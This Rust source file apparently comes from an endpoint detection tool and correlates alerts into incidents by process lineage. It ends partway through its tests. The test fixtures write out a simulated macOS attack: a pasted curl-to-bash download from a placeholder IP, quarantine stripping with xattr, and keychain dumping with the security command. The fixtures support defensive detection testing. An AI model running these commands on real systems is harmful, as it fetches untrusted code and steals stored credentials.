//! Groups alerts that share process lineage on one host into incidents.

use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet};

use anyhow::Result;
use chrono::{DateTime, Duration, SecondsFormat, Utc};
use nightjar_detect::Severity;
use rusqlite::{Connection, OptionalExtension, params};
use serde::Serialize;

pub type IncidentId = i64;

pub const SCHEMA: &str = r#"
CREATE TABLE IF NOT EXISTS incidents (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    host TEXT NOT NULL,
    title TEXT NOT NULL,
    root TEXT NOT NULL,
    root_path TEXT NOT NULL,
    session TEXT,
    first_time TEXT NOT NULL,
    last_time TEXT NOT NULL,
    tactics TEXT NOT NULL,
    severity TEXT NOT NULL,
    score INTEGER NOT NULL,
    alert_count INTEGER NOT NULL,
    status TEXT NOT NULL DEFAULT 'open'
);
CREATE INDEX IF NOT EXISTS incidents_host ON incidents (host, last_time);
CREATE INDEX IF NOT EXISTS incidents_score ON incidents (score);

CREATE TABLE IF NOT EXISTS incident_alerts (
    alert INTEGER PRIMARY KEY REFERENCES alerts (id) ON DELETE CASCADE,
    incident INTEGER NOT NULL REFERENCES incidents (id) ON DELETE CASCADE
);
CREATE INDEX IF NOT EXISTS incident_alerts_incident ON incident_alerts (incident);
"#;

/// ATT&CK enterprise tactics in kill-chain order, spelled the way rules spell them.
pub const KILL_CHAIN: [&str; 14] = [
    "reconnaissance",
    "resource_development",
    "initial_access",
    "execution",
    "persistence",
    "privilege_escalation",
    "defense_evasion",
    "credential_access",
    "discovery",
    "lateral_movement",
    "collection",
    "command_and_control",
    "exfiltration",
    "impact",
];

const MAX_DEPTH: usize = 64;
const SHELLS: [&str; 8] = ["sh", "bash", "zsh", "dash", "fish", "ksh", "tcsh", "csh"];

/// One process image as the server's process table knows it.
#[derive(Debug, Clone)]
pub struct Image {
    pub key: String,
    pub parent: Option<String>,
    pub path: String,
    pub args: Vec<String>,
    pub exec_from: Option<String>,
}

pub trait ProcessLineage {
    fn image(&self, host: &str, key: &str) -> Option<Image>;
}

impl ProcessLineage for crate::store::Store {
    fn image(&self, host: &str, key: &str) -> Option<Image> {
        let p = self.process(host, key).ok().flatten()?;
        Some(Image { key: p.key, parent: p.parent, path: p.path, args: p.args, exec_from: p.exec_from })
    }
}

#[derive(Debug, Clone)]
pub struct AlertRef {
    pub id: i64,
    pub host: String,
    pub time: DateTime<Utc>,
    pub severity: Severity,
    pub tactic: String,
    pub techniques: Vec<String>,
    pub process: String,
}

impl AlertRef {
    pub fn new(id: i64, a: &nightjar_detect::Alert) -> Self {
        Self {
            id,
            host: a.host.clone(),
            time: a.time,
            severity: a.severity,
            tactic: a.tactic.clone(),
            techniques: a.techniques.clone(),
            process: a.process.clone(),
        }
    }
}

#[derive(Debug, Clone, PartialEq)]
enum Up {
    Boundary,
    Missing(String),
    Node(String),
}

#[derive(Debug, Clone)]
struct Node {
    image: String,
    path: String,
    aliases: Vec<String>,
    up: Up,
}

/// The alert's process and its ancestors below the session boundary, nearest first,
/// keyed by the first image of each pid lifetime so exec'd images count as one process.
struct Chain {
    nodes: Vec<(String, Node)>,
    session: Option<String>,
    own_path: String,
}

impl Chain {
    fn aliases(&self) -> impl Iterator<Item = &str> {
        self.nodes.iter().flat_map(|(_, n)| n.aliases.iter().map(String::as_str))
    }
}

fn base(path: &str) -> &str {
    path.rsplit('/').next().unwrap_or(path)
}

fn session_label(name: &str) -> Option<&'static str> {
    Some(match name {
        "Terminal" => "Terminal",
        n if n == "iTerm2" || n.starts_with("iTermServer") => "iTerm",
        "sshd" | "sshd-session" => "SSH",
        "tmux" => "tmux",
        "screen" => "screen",
        "stable" | "Warp" => "Warp",
        "alacritty" | "Alacritty" => "Alacritty",
        "kitty" => "kitty",
        "wezterm-gui" => "WezTerm",
        "ghostty" | "Ghostty" => "Ghostty",
        "Code Helper" | "Code Helper (Plugin)" => "VS Code",
        _ => return None,
    })
}

fn is_session_host(name: &str) -> bool {
    session_label(name).is_some()
        || matches!(name, "launchd" | "kernel_task" | "loginwindow" | "login" | "xpcproxy" | "WindowServer" | "cron" | "atrun")
}

/// Everything from the user's interactive shell upwards is shared by unrelated work, so no
/// incident may join there. A shell counts as the session shell when it is a login shell,
/// when a terminal, login or sshd started it, or when its parent is unknown.
fn is_boundary(img: &Image, lineage: &dyn ProcessLineage, host: &str) -> bool {
    let name = base(&img.path);
    if is_session_host(name) || img.key.starts_with("1.") || img.parent.is_none() {
        return true;
    }
    if !SHELLS.contains(&name) {
        return false;
    }
    let login = img.args.first().is_some_and(|a| a.starts_with('-')) || img.args.iter().any(|a| a == "-l" || a == "--login");
    login
        || match img.parent.as_deref().and_then(|p| lineage.image(host, p)) {
            Some(p) => is_session_host(base(&p.path)),
            None => true,
        }
}

fn canonical(img: &Image, lineage: &dyn ProcessLineage, host: &str) -> (String, Vec<String>) {
    let mut aliases = vec![img.key.clone()];
    let mut prev = img.exec_from.clone();
    while let Some(k) = prev {
        if aliases.len() > MAX_DEPTH || aliases.contains(&k) {
            break;
        }
        prev = lineage.image(host, &k).and_then(|i| i.exec_from);
        aliases.push(k);
    }
    (aliases.last().cloned().unwrap_or_default(), aliases)
}

fn session_above(mut img: Image, lineage: &dyn ProcessLineage, host: &str) -> Option<String> {
    for _ in 0..8 {
        if let Some(l) = session_label(base(&img.path)) {
            return Some(l.to_string());
        }
        img = lineage.image(host, img.parent.as_deref()?)?;
    }
    None
}

fn resolve(alert: &AlertRef, lineage: &dyn ProcessLineage) -> Chain {
    let host = alert.host.as_str();
    let mut nodes: Vec<(String, Node)> = Vec::new();
    let mut session = None;
    let mut cur = alert.process.clone();
    let mut first = true;
    let mut own_path = String::new();
    loop {
        let Some(img) = lineage.image(host, &cur) else {
            if first {
                let n = Node { image: cur.clone(), path: String::new(), aliases: vec![cur.clone()], up: Up::Boundary };
                nodes.push((cur, n));
            } else if let Some((_, last)) = nodes.last_mut() {
                last.up = Up::Missing(cur);
            }
            break;
        };
        if first {
            own_path = img.path.clone();
        }
        first = false;
        if is_boundary(&img, lineage, host) {
            session = session_above(img, lineage, host);
            break;
        }
        let (canon, aliases) = canonical(&img, lineage, host);
        if nodes.iter().any(|(c, _)| *c == canon) || nodes.len() >= MAX_DEPTH {
            break;
        }
        if let Some((_, child)) = nodes.last_mut() {
            child.up = Up::Node(canon.clone());
        }
        let parent = img.parent.clone();
        nodes.push((canon, Node { image: img.key, path: img.path, aliases, up: Up::Boundary }));
        match parent {
            Some(p) => cur = p,
            None => break,
        }
    }
    Chain { nodes, session, own_path }
}

#[derive(Debug, Clone)]
struct Member {
    id: i64,
    time: DateTime<Utc>,
    severity: Severity,
    tactic: String,
    techniques: Vec<String>,
    top: Option<String>,
}

#[derive(Debug, Clone)]
pub struct Incident {
    pub id: IncidentId,
    pub host: String,
    pub first: DateTime<Utc>,
    pub last: DateTime<Utc>,
    members: Vec<Member>,
    nodes: HashMap<String, Node>,
    aliases: HashSet<String>,
    session: Option<String>,
    fallback_root: (String, String),
}

/// What the API and the incidents table show for one incident.
#[derive(Debug, Clone, Serialize, PartialEq)]
pub struct Summary {
    pub id: IncidentId,
    pub host: String,
    pub title: String,
    pub root: String,
    pub root_path: String,
    pub session: Option<String>,
    pub first_time: String,
    pub last_time: String,
    pub tactics: Vec<String>,
    pub severity: Severity,
    pub score: u32,
    pub alerts: Vec<i64>,
}

fn stage(tactic: &str) -> usize {
    KILL_CHAIN.iter().position(|t| *t == tactic).unwrap_or(KILL_CHAIN.len())
}

fn tactic_phrase(t: &str) -> String {
    match t {
        "credential_access" => "credential theft".into(),
        "command_and_control" => "command and control traffic".into(),
        "collection" => "data collection".into(),
        "impact" => "destructive activity".into(),
        other => other.replace('_', " "),
    }
}

fn join_words(words: &[String]) -> String {
    match words {
        [] => String::new(),
        [one] => one.clone(),
        [rest @ .., last] => format!("{} and {last}", rest.join(", ")),
    }
}

fn ts(t: DateTime<Utc>) -> String {
    t.to_rfc3339_opts(SecondsFormat::Micros, true)
}

fn severity_text(s: Severity) -> &'static str {
    match s {
        Severity::Low => "low",
        Severity::Medium => "medium",
        Severity::High => "high",
        Severity::Critical => "critical",
    }
}

fn parse_severity(s: &str) -> Severity {
    match s {
        "critical" => Severity::Critical,
        "high" => Severity::High,
        "medium" => Severity::Medium,
        _ => Severity::Low,
    }
}

/// Length of the longest run of alerts, taken in time order, whose tactics move strictly
/// forward along the kill chain.
fn progression(members: &[Member]) -> usize {
    let mut ordered: Vec<&Member> = members.iter().collect();
    ordered.sort_by_key(|m| (m.time, m.id));
    let mut tails: Vec<usize> = Vec::new();
    for m in ordered {
        let s = stage(&m.tactic);
        match tails.binary_search(&s) {
            Ok(_) => {}
            Err(i) if i == tails.len() => tails.push(s),
            Err(i) => tails[i] = s,
        }
    }
    tails.len()
}

/// 0-100: the worst severity sets the floor, then each extra tactic, each forward step along
/// the kill chain in time order and (capped) each extra alert raise it.
pub fn score(max: Severity, distinct_tactics: usize, progression: usize, alerts: usize) -> u32 {
    let base = match max {
        Severity::Low => 10,
        Severity::Medium => 20,
        Severity::High => 35,
        Severity::Critical => 50,
    };
    let breadth = 10 * distinct_tactics.saturating_sub(1) as u32;
    let steps = 5 * progression.saturating_sub(1) as u32;
    let volume = (2 * alerts.saturating_sub(1) as u32).min(10);
    (base + breadth + steps + volume).min(100)
}

impl Incident {
    fn new(id: IncidentId, alert: &AlertRef) -> Self {
        Self {
            id,
            host: alert.host.clone(),
            first: alert.time,
            last: alert.time,
            members: Vec::new(),
            nodes: HashMap::new(),
            aliases: HashSet::new(),
            session: None,
            fallback_root: (alert.process.clone(), String::new()),
        }
    }

    fn attach(&mut self, alert: &AlertRef, chain: Chain) {
        self.first = self.first.min(alert.time);
        self.last = self.last.max(alert.time);
        if self.session.is_none() {
            self.session = chain.session;
        }
        let top = chain.nodes.last().map(|(c, _)| c.clone());
        if self.members.is_empty() {
            self.fallback_root.1 = chain.own_path.clone();
        }
        for (canon, node) in chain.nodes {
            self.aliases.extend(node.aliases.iter().cloned());
            match self.nodes.get_mut(&canon) {
                Some(n) if matches!(n.up, Up::Missing(_)) && !matches!(node.up, Up::Missing(_)) => n.up = node.up,
                Some(_) => {}
                None => {
                    self.nodes.insert(canon, node);
                }
            }
        }
        self.members.push(Member {
            id: alert.id,
            time: alert.time,
            severity: alert.severity,
            tactic: alert.tactic.clone(),
            techniques: alert.techniques.clone(),
            top,
        });
    }

    fn absorb(&mut self, other: Incident) {
        self.first = self.first.min(other.first);
        self.last = self.last.max(other.last);
        self.session = self.session.take().or(other.session);
        self.aliases.extend(other.aliases);
        for (canon, node) in other.nodes {
            match self.nodes.get_mut(&canon) {
                Some(n) if matches!(n.up, Up::Missing(_)) => n.up = node.up,
                Some(_) => {}
                None => {
                    self.nodes.insert(canon, node);
                }
            }
        }
        self.members.extend(other.members);
    }

    fn in_window(&self, t: DateTime<Utc>, window: Duration) -> bool {
        t >= self.first - window && t <= self.last + window
    }

    fn links(&self, chain: &Chain) -> bool {
        let pending = self.nodes.values().filter_map(|n| match &n.up {
            Up::Missing(k) if !self.aliases.contains(k) => Some(k.as_str()),
            _ => None,
        });
        let pending: HashSet<&str> = pending.collect();
        chain.nodes.iter().any(|(c, _)| self.nodes.contains_key(c)) || chain.aliases().any(|a| pending.contains(a))
    }

    fn is_top(&self, canon: &str) -> bool {
        match &self.nodes[canon].up {
            Up::Boundary => true,
            Up::Missing(k) => !self.aliases.contains(k),
            Up::Node(p) => !self.nodes.contains_key(p),
        }
    }

    /// The highest shared ancestor below the session boundary. When lineage is still
    /// incomplete there can be several tops; the one most alerts sit under wins.
    pub fn root(&self) -> (String, String) {
        let mut votes: BTreeMap<&str, (usize, DateTime<Utc>)> = BTreeMap::new();
        for m in &self.members {
            let Some(mut c) = m.top.as_deref() else { continue };
            let mut hops = 0;
            while !self.is_top(c) && hops < MAX_DEPTH {
                c = match &self.nodes[c].up {
                    Up::Node(p) => p.as_str(),
                    Up::Missing(k) => match self.nodes.iter().find(|(_, n)| n.aliases.contains(k)) {
                        Some((canon, _)) => canon.as_str(),
                        None => break,
                    },
                    Up::Boundary => break,
                };
                hops += 1;
            }
            let v = votes.entry(c).or_insert((0, m.time));
            v.0 += 1;
            v.1 = v.1.min(m.time);
        }
        votes
            .into_iter()
            .max_by(|a, b| a.1.0.cmp(&b.1.0).then(b.1.1.cmp(&a.1.1)))
            .map(|(c, _)| (self.nodes[c].image.clone(), self.nodes[c].path.clone()))
            .unwrap_or_else(|| self.fallback_root.clone())
    }

    pub fn tactics(&self) -> Vec<String> {
        let set: BTreeSet<(usize, &str)> = self.members.iter().map(|m| (stage(&m.tactic), m.tactic.as_str())).collect();
        set.into_iter().map(|(_, t)| t.to_string()).collect()
    }

    pub fn max_severity(&self) -> Severity {
        self.members.iter().map(|m| m.severity).max().unwrap_or(Severity::Low)
    }

    pub fn score(&self) -> u32 {
        score(self.max_severity(), self.tactics().len(), progression(&self.members), self.members.len())
    }

    pub fn alert_ids(&self) -> Vec<i64> {
        let mut m: Vec<&Member> = self.members.iter().collect();
        m.sort_by_key(|m| (m.time, m.id));
        m.into_iter().map(|m| m.id).collect()
    }

    pub fn title(&self) -> String {
        let mut words: Vec<String> = Vec::new();
        if self.members.iter().any(|m| m.techniques.iter().any(|t| t == "T1105")) {
            words.push("download".into());
        }
        words.extend(self.tactics().iter().map(|t| tactic_phrase(t)));
        words.dedup();
        let mut text = join_words(&words);
        if let Some(c) = text.get(0..1) {
            text.replace_range(0..1, &c.to_uppercase());
        }
        let (_, root_path) = self.root();
        let from = if root_path.is_empty() { String::new() } else { format!(" from {}", base(&root_path)) };
        let session = self
            .session
            .as_ref()
            .map(|s| {
                let article = if s == "SSH" || s.starts_with(['A', 'E', 'I', 'O', 'U', 'i']) { "an" } else { "a" };
                format!(" in {article} {s} session")
            })
            .unwrap_or_default();
        format!("{text} on {}{from}{session}", self.host)
    }

    pub fn summary(&self) -> Summary {
        let (root, root_path) = self.root();
        Summary {
            id: self.id,
            host: self.host.clone(),
            title: self.title(),
            root,
            root_path,
            session: self.session.clone(),
            first_time: ts(self.first),
            last_time: ts(self.last),
            tactics: self.tactics(),
            severity: self.max_severity(),
            score: self.score(),
            alerts: self.alert_ids(),
        }
    }
}

/// Incremental correlator: feed it every alert after it is stored, then call `save`.
pub struct Correlator {
    window: Duration,
    next_id: IncidentId,
    open: BTreeMap<IncidentId, Incident>,
    dirty: BTreeSet<IncidentId>,
    gone: BTreeSet<IncidentId>,
}

impl Correlator {
    pub const DEFAULT_WINDOW_MINUTES: i64 = 30;

    pub fn new(window: Duration) -> Self {
        Self { window, next_id: 1, open: BTreeMap::new(), dirty: BTreeSet::new(), gone: BTreeSet::new() }
    }

    /// Places the alert in an incident and returns its id. An alert that links several open
    /// incidents merges them into the oldest one.
    pub fn add_alert(&mut self, alert: AlertRef, lineage: &dyn ProcessLineage) -> IncidentId {
        self.prune(&alert.host, alert.time);
        let chain = resolve(&alert, lineage);
        let hits: Vec<IncidentId> = self
            .open
            .values()
            .filter(|i| i.host == alert.host && i.in_window(alert.time, self.window) && i.links(&chain))
            .map(|i| i.id)
            .collect();
        let id = match hits.first() {
            Some(&keep) => {
                for other in &hits[1..] {
                    if let Some(inc) = self.open.remove(other) {
                        self.open.get_mut(&keep).unwrap().absorb(inc);
                    }
                    self.dirty.remove(other);
                    self.gone.insert(*other);
                }
                keep
            }
            None => {
                let id = self.next_id;
                self.next_id += 1;
                self.open.insert(id, Incident::new(id, &alert));
                id
            }
        };
        self.open.get_mut(&id).unwrap().attach(&alert, chain);
        self.dirty.insert(id);
        id
    }

    #[cfg(test)]
    pub fn incident(&self, id: IncidentId) -> Option<&Incident> {
        self.open.get(&id)
    }

    #[cfg(test)]
    pub fn incidents(&self) -> impl Iterator<Item = &Incident> {
        self.open.values()
    }

    /// Drops incidents that can no longer take alerts. Twice the window leaves room for
    /// batches that arrive late; unsaved incidents are kept until `save` has written them.
    fn prune(&mut self, host: &str, now: DateTime<Utc>) {
        let cutoff = now - self.window * 2;
        self.open.retain(|id, i| i.host != host || i.last >= cutoff || self.dirty.contains(id));
    }

    /// Writes every incident changed since the last save and deletes merged ones.
    pub fn save(&mut self, db: &Connection) -> Result<()> {
        let tx = db.unchecked_transaction()?;
        for id in &self.gone {
            tx.execute("DELETE FROM incident_alerts WHERE incident = ?1", [id])?;
            tx.execute("DELETE FROM incidents WHERE id = ?1", [id])?;
        }
        for id in &self.dirty {
            let Some(inc) = self.open.get(id) else { continue };
            let s = inc.summary();
            tx.execute(
                "INSERT INTO incidents (id, host, title, root, root_path, session, first_time, last_time, tactics, severity, score, alert_count)
                 VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, ?9, ?10, ?11, ?12)
                 ON CONFLICT (id) DO UPDATE SET title = ?3, root = ?4, root_path = ?5, session = ?6, first_time = ?7,
                    last_time = ?8, tactics = ?9, severity = ?10, score = ?11, alert_count = ?12",
                params![
                    s.id,
                    s.host,
                    s.title,
                    s.root,
                    s.root_path,
                    s.session,
                    s.first_time,
                    s.last_time,
                    serde_json::to_string(&s.tactics)?,
                    severity_text(s.severity),
                    s.score,
                    s.alerts.len() as i64
                ],
            )?;
            let mut link = tx.prepare_cached(
                "INSERT INTO incident_alerts (alert, incident) VALUES (?1, ?2) ON CONFLICT (alert) DO UPDATE SET incident = ?2",
            )?;
            for a in &s.alerts {
                link.execute(params![a, s.id])?;
            }
        }
        tx.commit()?;
        self.dirty.clear();
        self.gone.clear();
        Ok(())
    }

    /// Rebuilds the incidents that can still take alerts after a restart, keeping their ids.
    pub fn resume(db: &Connection, lineage: &dyn ProcessLineage, now: DateTime<Utc>, window: Duration) -> Result<Self> {
        let mut c = Self::new(window);
        c.next_id = db.query_row(
            "SELECT MAX(COALESCE((SELECT seq FROM sqlite_sequence WHERE name = 'incidents'), 0), COALESCE((SELECT MAX(id) FROM incidents), 0)) + 1",
            [],
            |r| r.get(0),
        )?;
        let mut st = db.prepare(
            "SELECT i.id, a.id, a.host, a.time, a.severity, COALESCE(a.tactic, ''), a.technique, a.process
             FROM incidents i JOIN incident_alerts ia ON ia.incident = i.id JOIN alerts a ON a.id = ia.alert
             WHERE i.last_time >= ?1 ORDER BY i.id, a.time, a.id",
        )?;
        let rows = st.query_map([ts(now - window * 2)], |r| {
            let time: String = r.get(3)?;
            let sev: String = r.get(4)?;
            let tech: Option<String> = r.get(6)?;
            Ok((
                r.get::<_, i64>(0)?,
                AlertRef {
                    id: r.get(1)?,
                    host: r.get(2)?,
                    time: DateTime::parse_from_rfc3339(&time).map(|t| t.with_timezone(&Utc)).unwrap_or(now),
                    severity: parse_severity(&sev),
                    tactic: r.get(5)?,
                    techniques: tech.and_then(|t| serde_json::from_str(&t).ok()).unwrap_or_default(),
                    process: r.get(7)?,
                },
            ))
        })?;
        for row in rows {
            let (id, alert) = row?;
            let chain = resolve(&alert, lineage);
            c.open.entry(id).or_insert_with(|| Incident::new(id, &alert)).attach(&alert, chain);
        }
        Ok(c)
    }
}

#[derive(Debug, Serialize)]
pub struct IncidentRow {
    pub id: IncidentId,
    pub host: String,
    pub title: String,
    pub root: String,
    pub root_path: String,
    pub session: Option<String>,
    pub first_time: String,
    pub last_time: String,
    pub tactics: Vec<String>,
    pub severity: String,
    pub score: u32,
    pub alert_count: i64,
    pub status: String,
}

#[derive(Debug, Serialize)]
pub struct IncidentAlert {
    pub id: i64,
    pub rule: String,
    pub title: String,
    pub severity: String,
    pub tactic: Option<String>,
    pub techniques: Vec<String>,
    pub time: String,
    pub process: String,
    pub summary: String,
    pub status: String,
}

#[derive(Debug, Serialize)]
pub struct IncidentDetail {
    #[serde(flatten)]
    pub incident: IncidentRow,
    pub alerts: Vec<IncidentAlert>,
}

const ROW_COLS: &str =
    "id, host, title, root, root_path, session, first_time, last_time, tactics, severity, score, alert_count, status";

fn incident_row(r: &rusqlite::Row) -> rusqlite::Result<IncidentRow> {
    let tactics: String = r.get(8)?;
    Ok(IncidentRow {
        id: r.get(0)?,
        host: r.get(1)?,
        title: r.get(2)?,
        root: r.get(3)?,
        root_path: r.get(4)?,
        session: r.get(5)?,
        first_time: r.get(6)?,
        last_time: r.get(7)?,
        tactics: serde_json::from_str(&tactics).unwrap_or_default(),
        severity: r.get(9)?,
        score: r.get(10)?,
        alert_count: r.get(11)?,
        status: r.get(12)?,
    })
}

/// Newest activity first, then highest score.
pub fn list(db: &Connection, host: Option<&str>, min_score: Option<u32>, limit: usize) -> Result<Vec<IncidentRow>> {
    let mut st = db.prepare(&format!(
        "SELECT {ROW_COLS} FROM incidents WHERE (?1 IS NULL OR host = ?1) AND score >= ?2
         ORDER BY last_time DESC, score DESC, id DESC LIMIT ?3"
    ))?;
    let rows = st.query_map(params![host, min_score.unwrap_or(0), limit as i64], incident_row)?;
    Ok(rows.collect::<Result<_, _>>()?)
}

pub fn detail(db: &Connection, id: IncidentId) -> Result<Option<IncidentDetail>> {
    let Some(incident) = db.query_row(&format!("SELECT {ROW_COLS} FROM incidents WHERE id = ?1"), [id], incident_row).optional()?
    else {
        return Ok(None);
    };
    let mut st = db.prepare(
        "SELECT a.id, a.rule, a.title, a.severity, a.tactic, a.technique, a.time, a.process, a.summary, a.status
         FROM incident_alerts ia JOIN alerts a ON a.id = ia.alert WHERE ia.incident = ?1 ORDER BY a.time, a.id",
    )?;
    let alerts = st.query_map([id], |r| {
        let tech: Option<String> = r.get(5)?;
        Ok(IncidentAlert {
            id: r.get(0)?,
            rule: r.get(1)?,
            title: r.get(2)?,
            severity: r.get(3)?,
            tactic: r.get(4)?,
            techniques: tech.and_then(|t| serde_json::from_str(&t).ok()).unwrap_or_default(),
            time: r.get(6)?,
            process: r.get(7)?,
            summary: r.get(8)?,
            status: r.get(9)?,
        })
    })?;
    Ok(Some(IncidentDetail { incident, alerts: alerts.collect::<Result<_, _>>()? }))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[derive(Default)]
    struct Fake(HashMap<String, Image>);

    impl ProcessLineage for Fake {
        fn image(&self, _: &str, key: &str) -> Option<Image> {
            self.0.get(key).cloned()
        }
    }

    impl Fake {
        fn add(&mut self, key: &str, parent: Option<&str>, path: &str, args: &[&str], exec_from: Option<&str>) -> String {
            self.0.insert(
                key.into(),
                Image {
                    key: key.into(),
                    parent: parent.map(Into::into),
                    path: path.into(),
                    args: args.iter().map(|s| s.to_string()).collect(),
                    exec_from: exec_from.map(Into::into),
                },
            );
            key.into()
        }

        /// fork then exec, the way a shell launches a command: pid.1 is the fork child still
        /// running the parent's binary, pid.2 the exec'd image.
        fn spawn(&mut self, parent: &str, pid: i32, path: &str, args: &[&str]) -> String {
            let ppath = self.0[parent].path.clone();
            let child = self.add(&format!("{pid}.1"), Some(parent), &ppath, &[], None);
            self.add(&format!("{pid}.2"), Some(parent), path, args, Some(&child))
        }

        /// A user in Terminal at a login zsh: launchd, Terminal, login, -zsh.
        fn desktop() -> (Self, String) {
            let mut f = Fake::default();
            f.add("1.1", None, "/sbin/launchd", &[], None);
            let term = f.add("500.1", Some("1.1"), "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal", &[], None);
            let login = f.spawn(&term, 550, "/usr/bin/login", &["login", "-pf", "joe"]);
            let zsh = f.spawn(&login, 600, "/bin/zsh", &["-zsh"]);
            (f, zsh)
        }
    }

    const T0: i64 = 1_766_000_000;

    fn alert(id: i64, min: i64, process: &str, sev: Severity, tactic: &str, tech: &[&str]) -> AlertRef {
        AlertRef {
            id,
            host: "mac-1".into(),
            time: DateTime::from_timestamp(T0 + min * 60, 0).unwrap(),
            severity: sev,
            tactic: tactic.into(),
            techniques: tech.iter().map(|s| s.to_string()).collect(),
            process: process.into(),
        }
    }

    fn corr() -> Correlator {
        Correlator::new(Duration::minutes(30))
    }

    /// bash -c "$(curl ...)" pasted into Terminal: the script downloads a second stage, runs it,
    /// strips quarantine, drops a launch agent from python and dumps the keychain.
    fn paste_chain(f: &mut Fake, zsh: &str) -> Vec<AlertRef> {
        let bash = f.spawn(zsh, 610, "/bin/bash", &["/bin/bash", "-c", "$(curl -fsSL http://203.0.113.7/i.sh)"]);
        let curl = f.spawn(&bash, 611, "/usr/bin/curl", &["curl", "-fsSL", "http://203.0.113.7/a.sh", "-o", "/tmp/a.sh"]);
        let sh = f.spawn(&bash, 612, "/bin/sh", &["sh", "/tmp/a.sh"]);
        let xattr = f.spawn(&sh, 613, "/usr/bin/xattr", &["xattr", "-d", "com.apple.quarantine", "/tmp/agent"]);
        let py = f.spawn(&sh, 614, "/usr/bin/python3", &["python3", "-c", "import plistlib"]);
        let sec = f.spawn(&sh, 615, "/usr/bin/security", &["security", "dump-keychain", "-d"]);
        vec![
            alert(1, 0, &curl, Severity::High, "command_and_control", &["T1105"]),
            alert(2, 1, &sh, Severity::High, "execution", &["T1105", "T1204.002"]),
            alert(3, 2, &xattr, Severity::Medium, "defense_evasion", &["T1553.001"]),
            alert(4, 3, &py, Severity::Medium, "persistence", &["T1543.001"]),
            alert(5, 4, &sec, Severity::High, "credential_access", &["T1555.001"]),
        ]
    }

    #[test]
    fn paste_and_run_chain_is_one_incident_rooted_at_the_pasted_command() {
        let (mut f, zsh) = Fake::desktop();
        let alerts = paste_chain(&mut f, &zsh);
        let mut c = corr();
        let ids: BTreeSet<_> = alerts.into_iter().map(|a| c.add_alert(a, &f)).collect();
        assert_eq!(ids.len(), 1);
        let s = c.incident(*ids.first().unwrap()).unwrap().summary();
        assert_eq!((s.root.as_str(), s.root_path.as_str()), ("610.2", "/bin/bash"));
        assert_eq!(s.tactics, ["execution", "persistence", "defense_evasion", "credential_access", "command_and_control"]);
        assert_eq!(s.alerts, [1, 2, 3, 4, 5]);
        assert_eq!(s.severity, Severity::High);
        assert_eq!(s.session.as_deref(), Some("Terminal"));
        assert_eq!(
            s.title,
            "Download, execution, persistence, defense evasion, credential theft and command and control traffic on mac-1 from bash in a Terminal session"
        );
        assert_eq!(s.score, 35 + 40 + 10 + 8);
    }

    #[test]
    fn unrelated_chains_on_one_host_stay_apart() {
        let (mut f, zsh) = Fake::desktop();
        let mut c = corr();
        let a = paste_chain(&mut f, &zsh).into_iter().map(|a| c.add_alert(a, &f)).last().unwrap();

        let word = f.add("700.2", Some("1.1"), "/Applications/Microsoft Word.app/Contents/MacOS/Microsoft Word", &[], None);
        let sh = f.spawn(&word, 701, "/bin/sh", &["sh", "-c", "osascript -e ..."]);
        let osa = f.spawn(&sh, 702, "/usr/bin/osascript", &["osascript", "-e", "display dialog"]);
        let b1 = c.add_alert(alert(10, 5, &sh, Severity::High, "execution", &["T1204.002"]), &f);
        let b2 = c.add_alert(alert(11, 6, &osa, Severity::High, "credential_access", &["T1056.002"]), &f);
        assert_eq!(b1, b2);
        assert_ne!(a, b1);
        let s = c.incident(b1).unwrap().summary();
        assert_eq!(s.root_path, "/Applications/Microsoft Word.app/Contents/MacOS/Microsoft Word");
        assert_eq!(s.session, None);
        assert_eq!(s.title, "Execution and credential theft on mac-1 from Microsoft Word");
    }

    #[test]
    fn terminal_siblings_do_not_merge_through_the_shell() {
        let (mut f, zsh) = Fake::desktop();
        let curl = f.spawn(&zsh, 620, "/usr/bin/curl", &["curl", "-O", "http://203.0.113.7/x"]);
        let sec = f.spawn(&zsh, 621, "/usr/bin/security", &["security", "find-generic-password", "-w"]);
        let mut c = corr();
        let a = c.add_alert(alert(1, 0, &curl, Severity::Medium, "command_and_control", &["T1105"]), &f);
        let b = c.add_alert(alert(2, 1, &sec, Severity::High, "credential_access", &["T1555.001"]), &f);
        assert_ne!(a, b);
        assert_eq!(c.incident(a).unwrap().root().0, "620.2");
        assert_eq!(c.incident(b).unwrap().root().0, "621.2");

        let iterm = f.add("800.1", Some("1.1"), "/Applications/iTerm.app/Contents/MacOS/iTerm2", &[], None);
        let server = f.spawn(&iterm, 801, "/Applications/iTerm.app/Contents/MacOS/iTermServer-3.5.0", &[]);
        let bash = f.spawn(&server, 802, "/bin/bash", &["bash"]);
        let p1 = f.spawn(&bash, 803, "/usr/bin/python3", &["python3", "a.py"]);
        let p2 = f.spawn(&bash, 804, "/usr/bin/python3", &["python3", "b.py"]);
        let x = c.add_alert(alert(3, 2, &p1, Severity::Low, "discovery", &[]), &f);
        let y = c.add_alert(alert(4, 3, &p2, Severity::Low, "discovery", &[]), &f);
        assert_ne!(x, y, "a non-login bash started by iTermServer is still the session shell");
        assert_eq!(c.incident(x).unwrap().title(), "Discovery on mac-1 from python3 in an iTerm session");
    }

    #[test]
    fn alert_outside_the_window_opens_a_new_incident() {
        let (mut f, zsh) = Fake::desktop();
        let bash = f.spawn(&zsh, 610, "/bin/bash", &["bash", "-c", "x"]);
        let a = f.spawn(&bash, 611, "/usr/bin/curl", &["curl"]);
        let b = f.spawn(&bash, 612, "/bin/sh", &["sh"]);
        let d = f.spawn(&bash, 613, "/usr/bin/security", &["security"]);
        let mut c = corr();
        let first = c.add_alert(alert(1, 0, &a, Severity::Medium, "command_and_control", &[]), &f);
        let slid = c.add_alert(alert(2, 25, &b, Severity::Medium, "execution", &[]), &f);
        assert_eq!(first, slid, "25 minutes is inside the window");
        let still = c.add_alert(alert(3, 50, &d, Severity::Medium, "credential_access", &[]), &f);
        assert_eq!(first, still, "the window slides with the newest alert");
        let late = c.add_alert(alert(4, 81, &a, Severity::Medium, "command_and_control", &[]), &f);
        assert_ne!(first, late, "31 minutes after the last alert starts a new incident");
    }

    #[test]
    fn later_alert_linking_two_incidents_merges_them() {
        let (mut f, zsh) = Fake::desktop();
        // The stage-two sh and its two pythons started before the agent, so the process table
        // knows the pythons' parent key but has no record for the sh yet.
        let p1 = f.add("721.2", Some("720.2"), "/usr/bin/python3", &["python3", "beacon.py"], None);
